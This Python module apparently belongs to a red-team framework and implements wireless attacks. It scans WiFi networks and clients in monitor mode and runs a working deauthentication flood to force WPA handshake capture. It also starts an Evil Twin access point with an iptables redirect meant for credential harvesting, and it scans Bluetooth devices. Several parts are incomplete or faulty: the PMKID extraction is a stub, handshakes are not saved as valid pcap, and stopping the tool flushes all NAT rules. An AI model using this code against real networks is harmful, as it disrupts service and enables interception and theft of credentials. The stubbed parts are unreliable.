#!/usr/bin/env python3
"""
A-TIER WIRELESS SECURITY TESTING MODULE
Comprehensive wireless network security assessment framework.

Features:
- WiFi network discovery and analysis
- WPA/WPA2/WPA3 handshake capture
- PMKID attack
- Evil Twin AP
- Deauthentication attacks
- WPS attacks
- Bluetooth/BLE scanning
- Rogue AP detection

Author: Red Team Framework
Classification: Professional Use Only
"""

import asyncio
import os
import re
import time
import struct
import hashlib
import binascii
import subprocess
from typing import Dict, List, Any, Optional, Tuple
from dataclasses import dataclass, field
from enum import Enum
from concurrent.futures import ThreadPoolExecutor

from redteam_framework.core.logger import logger

# Optional imports
try:
    from scapy.all import *
    from scapy.layers.dot11 import (
        Dot11, Dot11Beacon, Dot11ProbeReq, Dot11ProbeResp,
        Dot11Auth, Dot11AssoReq, Dot11AssoResp, Dot11Deauth,
        Dot11Elt, Dot11QoS, RadioTap
    )
    from scapy.layers.eap import EAPOL
    conf.verb = 0
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False
    logger.warning("Scapy not installed - wireless features limited")


class WirelessSecurity(Enum):
    """Wireless security types."""
    OPEN = "open"
    WEP = "wep"
    WPA = "wpa"
    WPA2 = "wpa2"
    WPA3 = "wpa3"
    WPA_ENTERPRISE = "wpa_enterprise"
    UNKNOWN = "unknown"


class WirelessBand(Enum):
    """Wireless frequency bands."""
    BAND_2GHZ = "2.4GHz"
    BAND_5GHZ = "5GHz"
    BAND_6GHZ = "6GHz"


@dataclass
class AccessPoint:
    """Represents a wireless access point."""
    bssid: str
    ssid: str
    channel: int = 0
    frequency: int = 0
    signal: int = 0
    security: WirelessSecurity = WirelessSecurity.UNKNOWN
    cipher: str = ""
    auth: str = ""
    wps: bool = False
    band: WirelessBand = WirelessBand.BAND_2GHZ
    clients: List[str] = field(default_factory=list)
    first_seen: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)
    beacon_count: int = 0
    vendor: str = ""
    
    def to_dict(self) -> Dict:
        return {
            'bssid': self.bssid,
            'ssid': self.ssid,
            'channel': self.channel,
            'signal': self.signal,
            'security': self.security.value,
            'cipher': self.cipher,
            'auth': self.auth,
            'wps': self.wps,
            'band': self.band.value,
            'clients': len(self.clients),
            'vendor': self.vendor
        }


@dataclass
class WirelessClient:
    """Represents a wireless client."""
    mac: str
    associated_ap: str = ""
    probed_ssids: List[str] = field(default_factory=list)
    signal: int = 0
    first_seen: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)
    packets: int = 0
    vendor: str = ""
    
    def to_dict(self) -> Dict:
        return {
            'mac': self.mac,
            'associated_ap': self.associated_ap,
            'probed_ssids': self.probed_ssids,
            'signal': self.signal,
            'packets': self.packets,
            'vendor': self.vendor
        }


@dataclass
class CapturedHandshake:
    """Captured WPA handshake."""
    bssid: str
    ssid: str
    client_mac: str
    eapol_frames: List[bytes] = field(default_factory=list)
    pmkid: Optional[str] = None
    timestamp: float = field(default_factory=time.time)
    complete: bool = False


# ==================== VENDOR LOOKUP ====================

class VendorLookup:
    """MAC address vendor lookup."""
    
    # Common vendor OUI prefixes
    OUI_DATABASE = {
        '00:00:0C': 'Cisco',
        '00:01:42': 'Cisco',
        '00:03:FF': 'Microsoft',
        '00:0C:29': 'VMware',
        '00:14:BF': 'Linksys',
        '00:17:3F': 'Belkin',
        '00:18:39': 'Cisco-Linksys',
        '00:1A:2B': 'Ayecom',
        '00:1C:10': 'Cisco',
        '00:1E:58': 'D-Link',
        '00:22:6B': 'Cisco-Linksys',
        '00:24:01': 'D-Link',
        '00:25:00': 'Apple',
        '00:26:5A': 'D-Link',
        '00:50:F2': 'Microsoft',
        '08:00:27': 'VirtualBox',
        '3C:D9:2B': 'HP',
        '40:16:7E': 'ASUSTek',
        '5C:F9:38': 'Apple',
        '74:DA:38': 'EDIMAX',
        '80:1F:02': 'EDIMAX',
        '90:94:E4': 'D-Link',
        'A4:2B:B0': 'TP-LINK',
        'B0:48:7A': 'TP-LINK',
        'B8:27:EB': 'Raspberry Pi',
        'C4:E9:84': 'TP-LINK',
        'D8:50:E6': 'ASUSTek',
        'DC:A6:32': 'Raspberry Pi',
        'E0:CB:4E': 'ASUSTek',
        'F8:1A:67': 'TP-LINK',
    }
    
    @classmethod
    def lookup(cls, mac: str) -> str:
        """Lookup vendor from MAC address."""
        mac_upper = mac.upper()
        prefix = mac_upper[:8]
        return cls.OUI_DATABASE.get(prefix, 'Unknown')


# ==================== INTERFACE MANAGEMENT ====================

class WirelessInterface:
    """Manage wireless interface for monitoring."""
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.original_mode = None
        self.monitor_interface = None
    
    def enable_monitor_mode(self) -> bool:
        """Put interface into monitor mode."""
        try:
            # Check if airmon-ng is available
            result = subprocess.run(['which', 'airmon-ng'], capture_output=True)
            if result.returncode == 0:
                # Use airmon-ng
                subprocess.run(['airmon-ng', 'check', 'kill'], capture_output=True)
                result = subprocess.run(
                    ['airmon-ng', 'start', self.interface],
                    capture_output=True, text=True
                )
                # Parse output for new interface name
                match = re.search(r'\(monitor mode (?:enabled|vif enabled) on (\w+)\)', result.stdout)
                if match:
                    self.monitor_interface = match.group(1)
                else:
                    self.monitor_interface = f"{self.interface}mon"
                return True
            else:
                # Manual method
                subprocess.run(['ip', 'link', 'set', self.interface, 'down'], capture_output=True)
                subprocess.run(['iw', self.interface, 'set', 'type', 'monitor'], capture_output=True)
                subprocess.run(['ip', 'link', 'set', self.interface, 'up'], capture_output=True)
                self.monitor_interface = self.interface
                return True
        except Exception as e:
            logger.error(f"Failed to enable monitor mode: {e}")
            return False
    
    def disable_monitor_mode(self) -> bool:
        """Restore interface to managed mode."""
        try:
            iface = self.monitor_interface or self.interface
            
            result = subprocess.run(['which', 'airmon-ng'], capture_output=True)
            if result.returncode == 0:
                subprocess.run(['airmon-ng', 'stop', iface], capture_output=True)
            else:
                subprocess.run(['ip', 'link', 'set', iface, 'down'], capture_output=True)
                subprocess.run(['iw', iface, 'set', 'type', 'managed'], capture_output=True)
                subprocess.run(['ip', 'link', 'set', iface, 'up'], capture_output=True)
            
            return True
        except Exception as e:
            logger.error(f"Failed to disable monitor mode: {e}")
            return False
    
    def set_channel(self, channel: int) -> bool:
        """Set interface channel."""
        try:
            iface = self.monitor_interface or self.interface
            subprocess.run(['iw', iface, 'set', 'channel', str(channel)], capture_output=True)
            return True
        except:
            return False
    
    def get_interface(self) -> str:
        """Get current monitor interface name."""
        return self.monitor_interface or self.interface


# ==================== WIFI SCANNER ====================

class WiFiScanner:
    """
    WiFi network and client scanner.
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = WirelessInterface(interface)
        self.access_points: Dict[str, AccessPoint] = {}
        self.clients: Dict[str, WirelessClient] = {}
        self.running = False
    
    def scan(self, duration: int = 30, channel_hop: bool = True) -> Dict:
        """Scan for WiFi networks and clients."""
        if not SCAPY_AVAILABLE:
            return {'error': 'Scapy not available'}
        
        # Enable monitor mode
        if not self.interface.enable_monitor_mode():
            return {'error': 'Failed to enable monitor mode'}
        
        self.running = True
        self.access_points = {}
        self.clients = {}
        
        # Start channel hopping if requested
        if channel_hop:
            import threading
            hop_thread = threading.Thread(target=self._channel_hopper, daemon=True)
            hop_thread.start()
        
        try:
            # Start sniffing
            sniff(
                iface=self.interface.get_interface(),
                prn=self._process_packet,
                timeout=duration,
                store=0
            )
        except Exception as e:
            logger.error(f"Scan error: {e}")
        finally:
            self.running = False
            self.interface.disable_monitor_mode()
        
        return {
            'access_points': [ap.to_dict() for ap in self.access_points.values()],
            'clients': [c.to_dict() for c in self.clients.values()],
            'total_aps': len(self.access_points),
            'total_clients': len(self.clients)
        }
    
    def _channel_hopper(self):
        """Hop through WiFi channels."""
        channels_2g = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]
        channels_5g = [36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 149, 153, 157, 161, 165]
        
        all_channels = channels_2g + channels_5g
        
        while self.running:
            for channel in all_channels:
                if not self.running:
                    break
                self.interface.set_channel(channel)
                time.sleep(0.2)
    
    def _process_packet(self, pkt):
        """Process captured wireless packet."""
        if pkt.haslayer(Dot11Beacon):
            self._process_beacon(pkt)
        elif pkt.haslayer(Dot11ProbeResp):
            self._process_probe_response(pkt)
        elif pkt.haslayer(Dot11ProbeReq):
            self._process_probe_request(pkt)
        elif pkt.haslayer(Dot11) and pkt.type == 2:
            self._process_data_frame(pkt)
    
    def _process_beacon(self, pkt):
        """Process beacon frame."""
        bssid = pkt[Dot11].addr2
        if not bssid:
            return
        
        # Extract SSID
        ssid = ""
        try:
            ssid = pkt[Dot11Elt].info.decode('utf-8', errors='ignore')
        except:
            ssid = "<hidden>"
        
        # Determine security
        security = WirelessSecurity.OPEN
        cipher = ""
        auth = ""
        
        cap = pkt.sprintf("{Dot11Beacon:%Dot11Beacon.cap%}")
        if 'privacy' in cap:
            security = WirelessSecurity.WEP
        
        # Check for RSN (WPA2) and WPA
        crypto = set()
        while pkt:
            pkt = pkt.payload
            if isinstance(pkt, Dot11Elt):
                if pkt.ID == 48:  # RSN
                    security = WirelessSecurity.WPA2
                    crypto.add("WPA2")
                elif pkt.ID == 221 and pkt.info.startswith(b'\x00P\xf2\x01'):  # WPA
                    if security != WirelessSecurity.WPA2:
                        security = WirelessSecurity.WPA
                    crypto.add("WPA")
        
        cipher = '/'.join(crypto) if crypto else ""
        
        # Extract channel
        channel = 0
        try:
            if pkt.haslayer(RadioTap):
                channel = pkt[RadioTap].Channel
        except:
            pass
        
        # Extract signal strength
        signal = 0
        try:
            if pkt.haslayer(RadioTap):
                signal = pkt[RadioTap].dBm_AntSignal
        except:
            pass
        
        # Update or create AP
        if bssid in self.access_points:
            ap = self.access_points[bssid]
            ap.last_seen = time.time()
            ap.beacon_count += 1
            if signal:
                ap.signal = signal
        else:
            self.access_points[bssid] = AccessPoint(
                bssid=bssid,
                ssid=ssid,
                channel=channel,
                signal=signal,
                security=security,
                cipher=cipher,
                vendor=VendorLookup.lookup(bssid)
            )
    
    def _process_probe_response(self, pkt):
        """Process probe response frame."""
        # Similar to beacon processing
        self._process_beacon(pkt)
    
    def _process_probe_request(self, pkt):
        """Process probe request frame."""
        client_mac = pkt[Dot11].addr2
        if not client_mac or client_mac == 'ff:ff:ff:ff:ff:ff':
            return
        
        # Extract probed SSID
        ssid = ""
        try:
            ssid = pkt[Dot11Elt].info.decode('utf-8', errors='ignore')
        except:
            pass
        
        if client_mac in self.clients:
            client = self.clients[client_mac]
            client.last_seen = time.time()
            client.packets += 1
            if ssid and ssid not in client.probed_ssids:
                client.probed_ssids.append(ssid)
        else:
            self.clients[client_mac] = WirelessClient(
                mac=client_mac,
                probed_ssids=[ssid] if ssid else [],
                vendor=VendorLookup.lookup(client_mac)
            )
    
    def _process_data_frame(self, pkt):
        """Process data frame to identify associated clients."""
        # Get addresses
        addr1 = pkt.addr1  # Destination
        addr2 = pkt.addr2  # Source
        addr3 = pkt.addr3  # BSSID (usually)
        
        # Determine which is client and which is AP
        if addr1 in self.access_points:
            # Client to AP
            client_mac = addr2
            ap_mac = addr1
        elif addr2 in self.access_points:
            # AP to client
            client_mac = addr1
            ap_mac = addr2
        elif addr3 in self.access_points:
            # Using addr3 as BSSID
            if addr1 == addr3:
                client_mac = addr2
            else:
                client_mac = addr1
            ap_mac = addr3
        else:
            return
        
        if client_mac and client_mac != 'ff:ff:ff:ff:ff:ff':
            if client_mac in self.clients:
                self.clients[client_mac].associated_ap = ap_mac
                self.clients[client_mac].packets += 1
            else:
                self.clients[client_mac] = WirelessClient(
                    mac=client_mac,
                    associated_ap=ap_mac,
                    vendor=VendorLookup.lookup(client_mac)
                )
            
            # Add client to AP's client list
            if ap_mac in self.access_points:
                if client_mac not in self.access_points[ap_mac].clients:
                    self.access_points[ap_mac].clients.append(client_mac)


# ==================== HANDSHAKE CAPTURE ====================

class HandshakeCapture:
    """
    WPA/WPA2 handshake capture.
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = WirelessInterface(interface)
        self.handshakes: Dict[str, CapturedHandshake] = {}
        self.running = False
    
    def capture(self, target_bssid: str, channel: int, 
               timeout: int = 120, deauth: bool = True) -> Optional[CapturedHandshake]:
        """Capture WPA handshake."""
        if not SCAPY_AVAILABLE:
            return None
        
        # Enable monitor mode
        if not self.interface.enable_monitor_mode():
            return None
        
        # Set channel
        self.interface.set_channel(channel)
        
        self.running = True
        handshake_key = target_bssid.lower()
        
        # Start deauth if requested
        if deauth:
            import threading
            deauth_thread = threading.Thread(
                target=self._deauth_loop,
                args=(target_bssid,),
                daemon=True
            )
            deauth_thread.start()
        
        try:
            # Sniff for EAPOL packets
            sniff(
                iface=self.interface.get_interface(),
                prn=lambda pkt: self._process_eapol(pkt, target_bssid),
                timeout=timeout,
                stop_filter=lambda _: handshake_key in self.handshakes and self.handshakes[handshake_key].complete,
                store=0
            )
        finally:
            self.running = False
            self.interface.disable_monitor_mode()
        
        return self.handshakes.get(handshake_key)
    
    def _process_eapol(self, pkt, target_bssid: str):
        """Process EAPOL packet for handshake."""
        if not pkt.haslayer(EAPOL):
            return
        
        # Get addresses
        if pkt.haslayer(Dot11):
            addr1 = pkt[Dot11].addr1
            addr2 = pkt[Dot11].addr2
            addr3 = pkt[Dot11].addr3
        else:
            return
        
        # Check if this is for our target
        bssid = None
        client = None
        
        if addr3 and addr3.lower() == target_bssid.lower():
            bssid = addr3
            if addr1.lower() == target_bssid.lower():
                client = addr2
            else:
                client = addr1
        elif addr1 and addr1.lower() == target_bssid.lower():
            bssid = addr1
            client = addr2
        elif addr2 and addr2.lower() == target_bssid.lower():
            bssid = addr2
            client = addr1
        else:
            return
        
        if not bssid or not client:
            return
        
        handshake_key = bssid.lower()
        
        if handshake_key not in self.handshakes:
            self.handshakes[handshake_key] = CapturedHandshake(
                bssid=bssid,
                ssid="",
                client_mac=client
            )
        
        # Store EAPOL frame
        eapol_data = bytes(pkt[EAPOL])
        handshake = self.handshakes[handshake_key]
        handshake.eapol_frames.append(eapol_data)
        
        # Check if we have complete 4-way handshake
        if len(handshake.eapol_frames) >= 4:
            handshake.complete = True
            logger.info(f"Complete handshake captured for {bssid}")
    
    def _deauth_loop(self, target_bssid: str):
        """Send deauth packets to force reconnection."""
        if not SCAPY_AVAILABLE:
            return
        
        # Deauth to broadcast
        deauth = RadioTap() / Dot11(
            addr1='ff:ff:ff:ff:ff:ff',
            addr2=target_bssid,
            addr3=target_bssid
        ) / Dot11Deauth(reason=7)
        
        while self.running:
            try:
                sendp(deauth, iface=self.interface.get_interface(), 
                      count=5, inter=0.1, verbose=False)
            except:
                pass
            time.sleep(5)
    
    def save_handshake(self, bssid: str, output_path: str) -> bool:
        """Save captured handshake to file."""
        handshake_key = bssid.lower()
        if handshake_key not in self.handshakes:
            return False
        
        handshake = self.handshakes[handshake_key]
        
        # Create pcap file with EAPOL frames
        # This is simplified - real implementation would create proper pcap
        try:
            with open(output_path, 'wb') as f:
                for frame in handshake.eapol_frames:
                    f.write(frame)
            return True
        except:
            return False


# ==================== PMKID ATTACK ====================

class PMKIDAttack:
    """
    PMKID-based attack (clientless WPA attack).
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = WirelessInterface(interface)
        self.pmkids: Dict[str, str] = {}
    
    def capture_pmkid(self, target_bssid: str, channel: int, 
                     timeout: int = 30) -> Optional[str]:
        """Attempt to capture PMKID from AP."""
        if not SCAPY_AVAILABLE:
            return None
        
        # Enable monitor mode
        if not self.interface.enable_monitor_mode():
            return None
        
        self.interface.set_channel(channel)
        
        pmkid = None
        
        try:
            # Send association request to trigger PMKID
            # This is simplified - real implementation needs proper EAP negotiation
            
            # Sniff for first EAPOL message containing PMKID
            packets = sniff(
                iface=self.interface.get_interface(),
                timeout=timeout,
                lfilter=lambda pkt: pkt.haslayer(EAPOL),
                count=5
            )
            
            for pkt in packets:
                pmkid = self._extract_pmkid(pkt)
                if pmkid:
                    self.pmkids[target_bssid] = pmkid
                    break
        finally:
            self.interface.disable_monitor_mode()
        
        return pmkid
    
    def _extract_pmkid(self, pkt) -> Optional[str]:
        """Extract PMKID from EAPOL packet."""
        if not pkt.haslayer(EAPOL):
            return None
        
        try:
            eapol_data = bytes(pkt[EAPOL])
            
            # PMKID is in the RSN IE of the first EAPOL message
            # This is a simplified extraction
            # Real implementation would parse RSN IE properly
            
            # Look for PMKID pattern (16 bytes after specific marker)
            # ...
            
            return None  # Simplified - needs proper implementation
        except:
            return None


# ==================== EVIL TWIN AP ====================

class EvilTwinAP:
    """
    Evil Twin / Rogue AP attack.
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.running = False
        self.process = None
    
    def start(self, ssid: str, channel: int = 6, 
             captive_portal: bool = False) -> bool:
        """Start Evil Twin AP."""
        try:
            # Create hostapd config
            config = f"""
interface={self.interface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
"""
            
            # Write config
            config_path = '/tmp/hostapd_evil.conf'
            with open(config_path, 'w') as f:
                f.write(config)
            
            # Start hostapd
            self.process = subprocess.Popen(
                ['hostapd', config_path],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            
            self.running = True
            
            if captive_portal:
                self._setup_captive_portal()
            
            logger.info(f"Evil Twin AP started: {ssid} on channel {channel}")
            return True
            
        except Exception as e:
            logger.error(f"Failed to start Evil Twin: {e}")
            return False
    
    def _setup_captive_portal(self):
        """Setup captive portal for credential harvesting."""
        # Configure iptables for redirect
        try:
            subprocess.run([
                'iptables', '-t', 'nat', '-A', 'PREROUTING',
                '-p', 'tcp', '--dport', '80',
                '-j', 'REDIRECT', '--to-port', '8080'
            ], capture_output=True)
        except:
            pass
    
    def stop(self):
        """Stop Evil Twin AP."""
        if self.process:
            self.process.terminate()
            self.process = None
        
        self.running = False
        
        # Clean up iptables
        try:
            subprocess.run(['iptables', '-t', 'nat', '-F'], capture_output=True)
        except:
            pass
        
        logger.info("Evil Twin AP stopped")


# ==================== BLUETOOTH SCANNER ====================

class BluetoothScanner:
    """
    Bluetooth device scanner.
    """
    
    def scan(self, duration: int = 10) -> List[Dict]:
        """Scan for Bluetooth devices."""
        devices = []
        
        try:
            # Try using hcitool
            result = subprocess.run(
                ['hcitool', 'scan', '--flush'],
                capture_output=True, text=True, timeout=duration + 5
            )
            
            for line in result.stdout.strip().split('\n')[1:]:
                parts = line.strip().split('\t')
                if len(parts) >= 2:
                    devices.append({
                        'mac': parts[0],
                        'name': parts[1] if len(parts) > 1 else 'Unknown',
                        'type': 'classic'
                    })
        except subprocess.TimeoutExpired:
            pass
        except FileNotFoundError:
            logger.warning("hcitool not found")
        except Exception as e:
            logger.error(f"Bluetooth scan error: {e}")
        
        return devices
    
    def scan_ble(self, duration: int = 10) -> List[Dict]:
        """Scan for BLE devices."""
        devices = []
        
        try:
            # Try using hcitool lescan
            process = subprocess.Popen(
                ['hcitool', 'lescan'],
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL
            )
            
            time.sleep(duration)
            process.terminate()
            
            output = process.stdout.read().decode()
            
            seen = set()
            for line in output.strip().split('\n')[1:]:
                parts = line.strip().split(' ', 1)
                if len(parts) >= 1 and parts[0] not in seen:
                    seen.add(parts[0])
                    devices.append({
                        'mac': parts[0],
                        'name': parts[1] if len(parts) > 1 else 'Unknown',
                        'type': 'ble'
                    })
        except Exception as e:
            logger.error(f"BLE scan error: {e}")
        
        return devices


# ==================== MAIN WIRELESS TESTER ====================

class WirelessSecurityTester:
    """
    A-Tier Wireless Security Testing Framework.
    """
    
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.wifi_scanner = WiFiScanner(interface)
        self.handshake_capture = HandshakeCapture(interface)
        self.pmkid_attack = PMKIDAttack(interface)
        self.evil_twin = EvilTwinAP(interface)
        self.bt_scanner = BluetoothScanner()
    
    def scan_networks(self, duration: int = 30) -> Dict:
        """Scan for WiFi networks."""
        return self.wifi_scanner.scan(duration)
    
    def capture_handshake(self, bssid: str, channel: int, 
                         timeout: int = 120) -> Optional[Dict]:
        """Capture WPA handshake."""
        handshake = self.handshake_capture.capture(bssid, channel, timeout)
        if handshake:
            return {
                'bssid': handshake.bssid,
                'client': handshake.client_mac,
                'complete': handshake.complete,
                'frames': len(handshake.eapol_frames)
            }
        return None
    
    def attack_pmkid(self, bssid: str, channel: int) -> Optional[str]:
        """Attempt PMKID attack."""
        return self.pmkid_attack.capture_pmkid(bssid, channel)
    
    def start_evil_twin(self, ssid: str, channel: int = 6) -> bool:
        """Start Evil Twin AP."""
        return self.evil_twin.start(ssid, channel)
    
    def stop_evil_twin(self):
        """Stop Evil Twin AP."""
        self.evil_twin.stop()
    
    def scan_bluetooth(self) -> Dict:
        """Scan for Bluetooth devices."""
        classic = self.bt_scanner.scan()
        ble = self.bt_scanner.scan_ble()
        return {
            'classic': classic,
            'ble': ble,
            'total': len(classic) + len(ble)
        }
    
    def get_vulnerable_networks(self) -> List[Dict]:
        """Get list of potentially vulnerable networks."""
        vulnerable = []
        
        for ap in self.wifi_scanner.access_points.values():
            vulns = []
            
            if ap.security == WirelessSecurity.OPEN:
                vulns.append('No encryption')
            elif ap.security == WirelessSecurity.WEP:
                vulns.append('WEP (easily cracked)')
            
            if ap.wps:
                vulns.append('WPS enabled (vulnerable to brute force)')
            
            if vulns:
                vulnerable.append({
                    'bssid': ap.bssid,
                    'ssid': ap.ssid,
                    'security': ap.security.value,
                    'vulnerabilities': vulns
                })
        
        return vulnerable
